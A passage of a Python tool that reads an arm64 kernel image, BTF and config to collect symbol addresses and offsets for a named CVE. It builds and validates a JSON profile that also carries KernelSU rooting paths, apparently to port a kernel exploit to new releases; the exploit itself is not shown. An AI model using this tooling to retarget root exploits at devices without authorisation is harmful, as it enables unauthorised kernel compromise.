    "ksu_manager_apk_root": "directory holding the manager APK",
    "ksu_workdir": "runtime workdir (profile, logs, cache, markers)",
    "ksu_module_name": "kernelsu module name or file name",
    "ksu_ksud_name": "ksud file name",
    "ksu_ksud_path": "installed ksud path",
    "ksu_ksu_bin_dir": "installed KSU bin directory",
    "ksu_modules_dir": "KernelSU modules directory",
    "ksu_lib_subpath": "ksud library path for arm64",
    "ksu_lib_subpath_v8a": "ksud library path for arm64-v8a",
}


def explain_profile_fields():
    keys = ["format", "cve", "release", "arch", "label", "verified",
            "page_size"]
    keys += [k for k, _ in PROFILE_ADDRESSES]
    keys += [k for k, _, _ in PROFILE_INTS]
    keys += [k for k, _ in PROFILE_PM_STRINGS]
    keys += [k for k, _, _ in PROFILE_PM_INTS]
    keys += [k for k, _ in PROFILE_STRINGS]
    seen = set()
    missing = []
    for key in keys:
        if key in seen:
            continue
        seen.add(key)
        desc = PROFILE_FIELD_HELP.get(key)
        if desc is None:
            missing.append(key)
        print("%-32s %s" % (key, desc or "(no description)"))
    if missing:
        print("warning: missing help for %s" % ", ".join(missing),
              file=sys.stderr)
    return 0


def field_value(fields, name):
    for field in fields:
        if field["name"] == name:
            return field
    return None


def as_int(value):
    if value is None or isinstance(value, int):
        return value
    return int(value, 0)


def build_profile(release, fields, label=None):
    profile = {
        "format": PROFILE_META["format"],
        "cve": PROFILE_META["cve"],
        "release": release,
        "arch": PROFILE_META["arch"],
        "label": label or PROFILE_LABELS.get(
            release, "adapted from %s" % release),
        "verified": 0,
        "page_size": PROFILE_META["page_size"],
    }
    missing = []
    for key, name in PROFILE_ADDRESSES:
        field = field_value(fields, name)
        if field is None or field["value"] is None:
            missing.append(key)
            profile[key] = None
        else:
            profile[key] = str(field["value"])
    for key, name, fixed in PROFILE_INTS:
        if name is None:
            profile[key] = fixed
            continue
        field = field_value(fields, name)
        if field is None or field["value"] is None:
            missing.append(key)
            profile[key] = None
        else:
            profile[key] = as_int(field["value"])
    for key, value in PROFILE_PM_STRINGS:
        profile[key] = value
    for key, _name, fixed in PROFILE_PM_INTS:
        profile[key] = fixed
    for key, value in PROFILE_STRINGS:
        profile[key] = value
    bad = any(field["status"] in ("UNRESOLVED", "CHANGED")
              for field in fields)
    profile["verified"] = 1 if (release == VERIFIED_RELEASE and not missing
                                and not bad) else 0
    return profile


def symbol_diff(elf, baseline):
    if baseline is None:
        return []
    if os.path.isdir(baseline):
        baseline = os.path.join(baseline, "vmlinux.elf")
    rows = []
    base = Elf(baseline)
    try:
        for _macro, symbol in SYMBOLS:
            old = base.symbols.get(symbol)
            new = elf.symbols.get(symbol)
            if old is None and new is None:
                continue
            rows.append("%-32s old=%-18s new=%-18s" %
                        (symbol, hexv(old) if old is not None else "-",
                         hexv(new) if new is not None else "-"))
    finally:
        base.close()
    return rows


def validate_profile(profile):
    errors = []
    if not isinstance(profile, dict):
        return ["profile: not a JSON object"]
    if isinstance(profile.get("format"), bool) or profile.get("format") != 1:
        errors.append("format: expected 1")
    if profile.get("cve") != CVE:
        errors.append("cve: expected %s" % CVE)
    release = profile.get("release")
    if not isinstance(release, str) or not release:
        errors.append("release: missing or not a string")
    if profile.get("arch") != "arm64":
        errors.append("arch: expected arm64")
    label = profile.get("label")
    if not isinstance(label, str) or not label:
        errors.append("label: missing or not a string")
    verified = profile.get("verified")
    if isinstance(verified, bool) or verified not in (0, 1):
        errors.append("verified: expected 0 or 1")
    page_size = profile.get("page_size")
    if isinstance(page_size, bool) or not isinstance(page_size, int) \
            or page_size <= 0:
        errors.append("page_size: expected a positive integer")
    for key, _name in PROFILE_ADDRESSES:
        value = profile.get(key)
        if not isinstance(value, str) or not value.startswith("0x"):
            errors.append("%s: expected a 0x-prefixed string" % key)
        else:
            try:
                int(value, 16)
            except ValueError:
                errors.append("%s: not a hex integer" % key)
    for key, _name, _fixed in PROFILE_INTS:
        value = profile.get(key)
        if isinstance(value, bool) or not isinstance(value, int) or value < 0:
            errors.append("%s: expected a non-negative integer" % key)
    for key, _value in PROFILE_STRINGS:
        if not isinstance(profile.get(key), str):
            errors.append("%s: expected a string" % key)
    workdir = profile.get("ksu_workdir")
    if isinstance(workdir, str) and not workdir.startswith("/data/local/tmp/"):
        errors.append("ksu_workdir: expected a /data/local/tmp/ prefix")
    for key in ("ksu_ksud_path", "ksu_ksu_bin_dir", "ksu_modules_dir"):
        value = profile.get(key)
        if isinstance(value, str) and not value.startswith("/data/adb/"):
            errors.append("%s: expected a /data/adb/ prefix" % key)
    for key in ("ksu_module_name", "ksu_ksud_name"):
        value = profile.get(key)
        if isinstance(value, str) and "/" in value:
            errors.append("%s: expected a basename" % key)
    for key in ("ksu_lib_subpath", "ksu_lib_subpath_v8a"):
        value = profile.get(key)
        if isinstance(value, str) and not value.startswith("lib/"):
            errors.append("%s: expected a lib/ prefix" % key)
    if verified == 1:
        if release != VERIFIED_RELEASE:
            errors.append(
                "verified: only %s may be marked verified" % VERIFIED_RELEASE)
        for key, _name in PROFILE_ADDRESSES:
            if profile.get(key) is None:
                errors.append("%s: null in a verified profile" % key)
        for key, _name, _fixed in PROFILE_INTS:
            if profile.get(key) is None:
                errors.append("%s: null in a verified profile" % key)
    return errors


def print_report(release, release_source, elf_path, btf_path, fields, profile,
                 diff):
    print("%s static adaptation report" % CVE)
    print("release: %s (%s)" % (release, release_source))
    print("vmlinux: %s" % elf_path)
    print("btf    : %s" % (btf_path or "not provided"))
    print()
    print("%-30s %-20s %-11s %s" % ("FIELD", "VALUE", "STATUS", "EVIDENCE"))
    for field in fields:
        value = field["value"] if field["value"] is not None else "-"
        print("%-30s %-20s %-11s %s" %
              (field["name"], value, field["status"], field["evidence"]))
    print()
    print("JSON profile (source of truth):")
    print(json.dumps(profile, indent=2))
    if diff:
        print()
        print("Symbol diff against baseline:")
        for row in diff:
            print("  " + row)
    assumed = [f for f in fields if f["status"] == "ASSUMED"]
    if assumed:
        print()
        print("Assumed values (verify against the kernel config):")
        for field in assumed:
            print("  %s: %s" % (field["name"], field["evidence"]))
    bad = [f for f in fields
           if f["status"] in ("UNRESOLVED", "CHANGED")]
    if bad:
        print()
        print("%d field(s) need attention." % len(bad))


def write_outputs(out_dir, report):
    os.makedirs(out_dir, exist_ok=True)
    with open(os.path.join(out_dir, "adaptation.json"), "w") as f:
        json.dump(report, f, indent=2)
        f.write("\n")
    md = []
    md.append("# %s adaptation report" % CVE)
    md.append("")
    md.append("- release: `%s` (%s)" % (report["release"],
                                        report["release_source"]))
    md.append("- vmlinux: `%s`" % report["vmlinux"])
    md.append("- btf: `%s`" % (report["btf"] or "not provided"))
    md.append("- config: `%s`" % (report["config"] or "not provided"))
    md.append("")
    md.append("| field | value | status | evidence |")
    md.append("|---|---|---|---|")
    for field in report["fields"]:
        value = field["value"] if field["value"] is not None else "-"
        md.append("| `%s` | `%s` | %s | %s |" %
                  (field["name"], value, field["status"], field["evidence"]))
    md.append("")
    md.append("## Suggested JSON profile (source of truth)")
    md.append("")
    md.append("```json")
    md.append(json.dumps(report["profile"], indent=2))
    md.append("```")
    md.append("")
    with open(os.path.join(out_dir, "ADAPTATION.generated.md"), "w") as f:
        f.write("\n".join(md))
    with open(os.path.join(out_dir, "adaptation-symbols.txt"), "w") as f:
        if report["symbol_diff"]:
            f.write("\n".join(report["symbol_diff"]) + "\n")
        else:
            f.write("# no --baseline provided; no symbol diff\n")
    profile_path = os.path.join(out_dir, "%s.json" % report["release"])
    with open(profile_path, "w") as f:
        json.dump(report["profile"], f, indent=2)
        f.write("\n")


def main():
    parser = Parser(description="Static adaptation report for %s" % CVE)
    parser.add_argument("--release-dir",
                        help="kernel release directory (vmlinux.elf + BTF)")
    parser.add_argument("--vmlinux", help="explicit vmlinux ELF")
    parser.add_argument("--btf", help="explicit BTF file")
    parser.add_argument("--config", help="explicit kernel config file")
    parser.add_argument("--baseline", help="baseline release directory")
    parser.add_argument("--profile",
                        help="write the flat JSON profile to this path")
    parser.add_argument("--validate",
                        help="validate an existing JSON profile and exit")
    parser.add_argument("--require-release",
                        help="fail unless the profile release is this string")
    parser.add_argument("--out",
                        help="write adaptation.json/Markdown/diff and "
                             "<release>.json here")
    parser.add_argument("--json", action="store_true",
                        help="print the JSON report (including profile)")
    parser.add_argument("--release", help="release string override")
    parser.add_argument("--explain", action="store_true",
                        help="print per-key profile field help and exit")
    args = parser.parse_args()

    if args.explain:
        return explain_profile_fields()

    if args.validate:
        path = args.validate
        if not os.path.exists(path):
            print("error: profile not found: %s" % path, file=sys.stderr)
            return 3
        try:
            with open(path) as f:
                profile = json.load(f)
        except (OSError, ValueError) as exc:
            print("error: cannot read profile %s: %s" % (path, exc),
                  file=sys.stderr)
            return 3
        errors = validate_profile(profile)
        if args.require_release and                 profile.get("release") != args.require_release:
            errors.append("release: expected %s, got %s" %
                          (args.require_release, profile.get("release")))
        if errors:
            for err in errors:
                print("profile: %s" % err, file=sys.stderr)
            return 2
        print("profile OK: %s (%s)" % (profile.get("release"), path))
        return 0

    release_dir = None
    if args.release_dir:
        release_dir = os.path.abspath(args.release_dir)
        vmlinux = args.vmlinux or os.path.join(release_dir, "vmlinux.elf")
        default_btf = None
        for name in ("ylp-btf.bin", "vmlinux-btf.elf"):
            candidate = os.path.join(release_dir, name)
            if os.path.exists(candidate):
                default_btf = candidate
                break
        btf_path = args.btf or default_btf
    elif args.vmlinux:
        vmlinux = args.vmlinux
        btf_path = args.btf
    else:
        parser.error("one of --release-dir or --vmlinux is required")

    try:
        if not os.path.exists(vmlinux):
            raise ValueError("vmlinux not found: %s" % vmlinux)
        if btf_path and not os.path.exists(btf_path):
            raise ValueError("BTF not found: %s" % btf_path)
        if args.config and not os.path.exists(args.config):
            raise ValueError("config not found: %s" % args.config)

        elf = Elf(vmlinux)
        try:
            banner_release = find_release(elf)
            if args.release:
                release = args.release
                release_source = "user"
            elif banner_release:
                release = banner_release
                release_source = "banner"
            else:
                base = release_dir or os.path.dirname(os.path.abspath(vmlinux))
                release = os.path.basename(base.rstrip("/")) or "unknown"
                release_source = "directory"

            btf = None
            btf_error = None
            if btf_path:
                try:
                    btf = BTF(btf_path)
                except (ValueError, OSError, ELFError) as exc:
                    if args.btf:
                        raise ValueError("BTF unusable: %s" % exc)
                    btf_error = str(exc)

            config_path = args.config or find_config(release_dir, vmlinux)
            mode = mem_alloc_mode(config_path)
            fields = collect(elf, btf, mode, config_path)
            if args.release and banner_release and \
                    args.release != banner_release:
                fields.append({
                    "name": "banner_release",
                    "value": banner_release,
                    "status": "INFO",
                    "evidence": "--release override differs from banner",
                })
            if btf_error:
                fields.append({
                    "name": "btf_error",
                    "value": btf_error,
                    "status": "INFO",
                    "evidence": "auto-detected BTF was ignored",
                })
            if args.require_release and release != args.require_release:
                print("error: release %s != required %s" %
                      (release, args.require_release), file=sys.stderr)
                return 2
            profile = build_profile(release, fields)
            errors = validate_profile(profile)
            if errors:
                for err in errors:
                    print("error: %s" % err, file=sys.stderr)
                return 2
            diff = symbol_diff(elf, args.baseline)
            report = {
                "cve": CVE,
                "release": release,
                "release_source": release_source,
                "banner_release": banner_release,
                "vmlinux": os.path.abspath(vmlinux),
                "btf": os.path.abspath(btf_path) if btf_path else None,
                "config": os.path.abspath(config_path) if config_path else None,
                "fields": fields,
                "profile": profile,
                "symbol_diff": diff,
            }
            if args.json:
                print(json.dumps(report, indent=2))
            else:
                print_report(release, release_source, vmlinux, btf_path,
                             fields, profile, diff)
            if args.profile:
                parent = os.path.dirname(os.path.abspath(args.profile))
                if parent and not os.path.isdir(parent):
                    os.makedirs(parent, exist_ok=True)
                with open(args.profile, "w") as f:
                    json.dump(profile, f, indent=2)
                    f.write("\n")
                print("[*] wrote %s" % args.profile, file=sys.stderr)
            if args.out:
                write_outputs(args.out, report)
            bad = [f for f in fields
                   if f["status"] in ("UNRESOLVED", "CHANGED")]
            return 2 if bad else 0
        finally:
            elf.close()
    except (OSError, ValueError, ELFError) as exc:
        print("error: %s" % exc, file=sys.stderr)
        return 3


if __name__ == "__main__":
    sys.exit(main())
